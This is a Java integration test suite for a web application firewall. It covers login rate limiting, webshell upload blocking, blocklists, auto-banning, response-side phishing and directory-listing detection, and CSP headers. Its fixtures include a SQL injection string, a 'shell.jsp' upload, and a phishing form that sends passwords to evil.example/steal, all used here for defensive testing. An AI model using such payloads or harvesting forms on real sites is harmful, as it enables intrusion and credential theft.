package com.openweb.owc.tests;

import static org.assertj.core.api.Assertions.assertThat;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;

import jakarta.servlet.http.HttpServlet;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import com.openweb.owc.bootstrap.OwcServer;
import com.openweb.owc.bootstrap.OwcServerBuilder;
import com.openweb.owc.core.lifecycle.LifecycleState;

/**
 * Phase 10 P2/P3 集成：登录撞库 429、上传木马 403、威胁情报 blocklist、自动封禁、响应侧 CRS 950–956、
 * 响应钓鱼 403、CSP 响应头。
 */
class WafP2P3IntegrationTest {

    @TempDir
    Path tempDir;

    private OwcServer server;
    private HttpClient http;

    public static class HelloServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/plain;charset=UTF-8");
            resp.getWriter().write("hello");
        }
    }

    public static class EchoServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/plain;charset=UTF-8");
            resp.getWriter().write("ok:" + req.getRequestURI());
        }

        @Override
        protected void doPost(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/plain;charset=UTF-8");
            resp.getWriter().write("ok-post");
        }
    }

    public static class LeakServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            resp.getWriter().write("<html><head><title>Index of /secret</title></head><body>"
                    + "<h1>Index of /secret</h1><a href=\"../\">Parent</a></body></html>");
        }
    }

    public static class PhishServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            resp.getWriter().write("<html><body><form method=\"post\" action=\"https://evil.example/steal\">"
                    + "<input name=\"pwd\"></form></body></html>");
        }
    }

    public static class PageServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            resp.getWriter().write("<html><body><h1>Normal page</h1></body></html>");
        }
    }

    @AfterEach
    void tearDown() throws Exception {
        if (server != null) {
            if (server.getState() == LifecycleState.STARTED) {
                server.stop();
            }
            if (server.getState() != LifecycleState.DESTROYED) {
                server.destroy();
            }
        }
    }

    private void start(String wafJson) throws Exception {
        Path conf = tempDir.resolve("conf");
        Files.createDirectories(conf);
        Path cfg = conf.resolve("server.json");
        Files.writeString(cfg, "{ \"waf\": " + wafJson + " }", StandardCharsets.UTF_8);
        server = OwcServerBuilder.create().baseDir(tempDir).configFile(cfg).port(0)
                .webapp(ctx -> {
                    ctx.addServlet("hello", HelloServlet.class).addMapping("/hello");
                    ctx.addServlet("login", EchoServlet.class).addMapping("/login");
                    ctx.addServlet("upload", EchoServlet.class).addMapping("/upload");
                    ctx.addServlet("leak", LeakServlet.class).addMapping("/leak");
                    ctx.addServlet("phish", PhishServlet.class).addMapping("/phish");
                    ctx.addServlet("page", PageServlet.class).addMapping("/page");
                    ctx.addServlet("secret", EchoServlet.class).addMapping("/secret");
                })
                .start();
        http = HttpClient.newBuilder().version(HttpClient.Version.HTTP_1_1)
                .connectTimeout(Duration.ofSeconds(3)).build();
    }

    private HttpResponse<String> get(String path, String... headers) throws Exception {
        HttpRequest.Builder b = HttpRequest.newBuilder(URI.create("http://127.0.0.1:" + server.port() + path))
                .timeout(Duration.ofSeconds(15)).GET();
        for (int i = 0; i + 1 < headers.length; i += 2) {
            b.header(headers[i], headers[i + 1]);
        }
        return http.send(b.build(), HttpResponse.BodyHandlers.ofString());
    }

    private HttpResponse<String> post(String path, String contentType, byte[] body) throws Exception {
        return http.send(HttpRequest.newBuilder(URI.create("http://127.0.0.1:" + server.port() + path))
                .timeout(Duration.ofSeconds(15)).header("Content-Type", contentType)
                .POST(HttpRequest.BodyPublishers.ofByteArray(body)).build(), HttpResponse.BodyHandlers.ofString());
    }

    private static byte[] multipart(String boundary, String filename, String contentType, byte[] content) {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.writeBytes(("--" + boundary + "\r\nContent-Disposition: form-data; name=\"file\"; filename=\"" + filename
                + "\"\r\nContent-Type: " + contentType + "\r\n\r\n").getBytes(StandardCharsets.ISO_8859_1));
        bos.writeBytes(content);
        bos.writeBytes(("\r\n--" + boundary + "--\r\n").getBytes(StandardCharsets.ISO_8859_1));
        return bos.toByteArray();
    }

    // ------------------------------------------------------------------ 1) 登录撞库

    @Test
    void loginRateLimitReturns429WithRetryAfter() throws Exception {
        start("""
                { "enabled": true, "mode": "block",
                  "login": { "enabled": true, "paths": ["/login"],
                             "ip": { "maxAttempts": 3, "windowSeconds": 60, "blockSeconds": 120 },
                             "account": { "maxAttempts": 100 } } }
                """);
        byte[] body = "account=u1&password=Abc%40123456".getBytes(StandardCharsets.UTF_8);
        for (int i = 0; i < 2; i++) {
            HttpResponse<String> r = post("/login", "application/x-www-form-urlencoded", body);
            assertThat(r.statusCode()).isEqualTo(200);
            assertThat(r.body()).isEqualTo("ok-post");
        }
        HttpResponse<String> blocked = post("/login", "application/x-www-form-urlencoded", body);
        assertThat(blocked.statusCode()).isEqualTo(429);
        assertThat(blocked.headers().firstValue("Retry-After")).isPresent();
        assertThat(blocked.headers().firstValue("X-OWC-WAF")).contains("blocked");
        assertThat(blocked.body()).contains("Too many requests").contains("429 Forbidden");
        // 其他路径不受限
        assertThat(get("/hello").statusCode()).isEqualTo(200);
        String log = Files.readString(tempDir.resolve("logs/waf.log"), StandardCharsets.UTF_8);
        assertThat(log).contains("LOGIN-IP-RATE").contains("\"ruleFamily\":\"LOGIN\"").contains("retryAfter");
        @SuppressWarnings("unchecked")
        java.util.Map<String, Object> stats = (java.util.Map<String, Object>) server.wafManager().status().get("stats");
        assertThat(((Number) stats.get("loginBlocked")).longValue()).isGreaterThanOrEqualTo(1);
    }

    @Test
    void loginDetectModeLogsOnly() throws Exception {
        start("""
                { "enabled": true, "mode": "detect",
                  "login": { "enabled": true, "paths": ["/login"], "ip": { "maxAttempts": 2 } } }
                """);
        byte[] body = "account=u1&password=x".getBytes(StandardCharsets.UTF_8);
        assertThat(post("/login", "application/x-www-form-urlencoded", body).statusCode()).isEqualTo(200);
        HttpResponse<String> r = post("/login", "application/x-www-form-urlencoded", body);
        assertThat(r.statusCode()).isEqualTo(200);
        assertThat(r.headers().firstValue("X-OWC-WAF")).contains("detected");
        String log = Files.readString(tempDir.resolve("logs/waf.log"), StandardCharsets.UTF_8);
        assertThat(log).contains("LOGIN-IP-RATE").contains("\"action\":\"detected\"");
    }

    // ------------------------------------------------------------------ 2) 上传木马

    @Test
    void uploadWebshellBlockedAndBenignAllowed() throws Exception {
        start("""
                { "enabled": true, "mode": "block",
                  "upload": { "enabled": true, "paths": ["/upload"] } }
                """);
        HttpResponse<String> bad = post("/upload", "multipart/form-data; boundary=B1",
                multipart("B1", "shell.jsp", "application/octet-stream", "x".getBytes()));
        assertThat(bad.statusCode()).isEqualTo(403);
        assertThat(bad.headers().firstValue("X-OWC-WAF")).contains("blocked");
        assertThat(bad.body()).doesNotContain("ok-post");

        HttpResponse<String> good = post("/upload", "multipart/form-data; boundary=B2",
                multipart("B2", "note.txt", "text/plain", "hello".getBytes()));
        assertThat(good.statusCode()).isEqualTo(200);
        assertThat(good.body()).isEqualTo("ok-post");

        String log = Files.readString(tempDir.resolve("logs/waf.log"), StandardCharsets.UTF_8);
        assertThat(log).contains("UPLOAD").contains("\"ruleFamily\":\"UPLOAD\"").contains("UPLOAD-EXT");
    }

    // ------------------------------------------------------------------ 3) 威胁情报 & 自动封禁

    @Test
    void threatIntelBlocklistBlocksByUaAndPath() throws Exception {
        Files.createDirectories(tempDir.resolve("conf/waf"));
        Files.writeString(tempDir.resolve("conf/waf/blocklist.json"), """
                { "source": "unit", "userAgents": ["BadBot"], "paths": ["^/secret"] }
                """);
        start("""
                { "enabled": true, "mode": "block",
                  "blocklist": { "enabled": true, "file": "conf/waf/blocklist.json" } }
                """);
        assertThat(get("/hello", "User-Agent", "BadBot/1.0").statusCode()).isEqualTo(403);
        assertThat(get("/hello", "User-Agent", "Mozilla/5.0").statusCode()).isEqualTo(200);
        assertThat(get("/secret").statusCode()).isEqualTo(403);
        String log = Files.readString(tempDir.resolve("logs/waf.log"), StandardCharsets.UTF_8);
        assertThat(log).contains("\"ruleFamily\":\"THREAT\"");
    }

    @Test
    void autoBanBlocksClientAfterRepeatedBlockedHits() throws Exception {
        start("""
                { "enabled": true, "mode": "block",
                  "autoban": { "enabled": true, "threshold": 2, "windowSeconds": 60, "banSeconds": 120 } }
                """);
        String sqli = "/hello?id=1%27%20OR%20%271%27%3D%271";
        assertThat(get(sqli).statusCode()).isEqualTo(403);
        assertThat(get(sqli).statusCode()).isEqualTo(403);
        // 已达阈值 → 之后即使正常请求也被自动封禁（ruleId 991101）
        HttpResponse<String> banned = get("/hello");
        assertThat(banned.statusCode()).isEqualTo(403);
        assertThat(banned.body()).contains("Request blocked by OWC WAF");
        String log = Files.readString(tempDir.resolve("logs/waf.log"), StandardCharsets.UTF_8);
        assertThat(log).contains("AUTOBAN").contains("991101");
        @SuppressWarnings("unchecked")
        java.util.Map<String, Object> stats = (java.util.Map<String, Object>) server.wafManager().status().get("stats");
        assertThat(((Number) stats.get("autobanBans")).longValue()).isGreaterThanOrEqualTo(1);
    }

    // ------------------------------------------------------------------ 4) 响应侧 CRS / 钓鱼 / CSP

    @Test
    void responseSideCrsBlocksDirectoryListingAndPhishing() throws Exception {
        start("""
                { "enabled": true, "mode": "block", "anomalyThreshold": 4,
                  "response": { "enabled": true, "crs": true, "phishing": true } }
                """);
        HttpResponse<String> leak = get("/leak");
        assertThat(leak.statusCode()).as("leak body=" + leak.body() + " headers=" + leak.headers().map()).isEqualTo(403);
        assertThat(leak.headers().firstValue("X-OWC-WAF")).contains("blocked");
        assertThat(leak.body()).contains("Request blocked by OWC WAF");

        HttpResponse<String> phish = get("/phish");
        assertThat(phish.statusCode()).isEqualTo(403);
        assertThat(phish.body()).contains("Request blocked by OWC WAF");

        assertThat(get("/page").statusCode()).isEqualTo(200);
        assertThat(get("/hello").statusCode()).isEqualTo(200);

        String log = Files.readString(tempDir.resolve("logs/waf.log"), StandardCharsets.UTF_8);
        assertThat(log).contains("\"ruleFamily\":\"950\"").contains("\"ruleFamily\":\"PHISHING\"")
                .contains("外域表单 action");
        @SuppressWarnings("unchecked")
        java.util.Map<String, Object> stats = (java.util.Map<String, Object>) server.wafManager().status().get("stats");
        assertThat(((Number) stats.get("responseBlocked")).longValue()).isGreaterThanOrEqualTo(1);
    }

    @Test
    void responseSideDetectModeLogsOnly() throws Exception {
        start("""
                { "enabled": true, "mode": "detect",
                  "response": { "enabled": true, "crs": true, "phishing": true } }
                """);
        HttpResponse<String> leak = get("/leak");
        assertThat(leak.statusCode()).isEqualTo(200);
        assertThat(leak.headers().firstValue("X-OWC-WAF")).contains("detected");
        assertThat(leak.body()).contains("Index of /secret");
        HttpResponse<String> phish = get("/phish");
        assertThat(phish.statusCode()).isEqualTo(200);
        assertThat(phish.headers().firstValue("X-OWC-WAF")).contains("detected");
        String log = Files.readString(tempDir.resolve("logs/waf.log"), StandardCharsets.UTF_8);
        assertThat(log).contains("\"action\":\"detected\"").contains("\"ruleFamily\":\"PHISHING\"")
                .contains("950130");
    }

    @Test
    void cspHeaderWorksEvenWhenRequestWafDisabled() throws Exception {
        start("""
                { "enabled": false,
                  "response": { "csp": { "enabled": true, "reportOnly": true, "policy": "default-src 'self'" } } }
                """);
        HttpResponse<String> r = get("/hello");
        assertThat(r.statusCode()).isEqualTo(200);
        assertThat(r.headers().firstValue("Content-Security-Policy-Report-Only"))
                .contains("default-src 'self'");
        assertThat(r.headers().firstValue("Content-Security-Policy")).isEmpty();
    }

    @Test
    void cspEnforceModeSetsHeader() throws Exception {
        start("""
                { "enabled": false,
                  "response": { "csp": { "enabled": true, "reportOnly": false, "policy": "default-src 'self'; frame-ancestors 'self'" } } }
                """);
        HttpResponse<String> r = get("/page");
        assertThat(r.statusCode()).isEqualTo(200);
        assertThat(r.headers().firstValue("Content-Security-Policy"))
                .contains("default-src 'self'; frame-ancestors 'self'");
    }
}
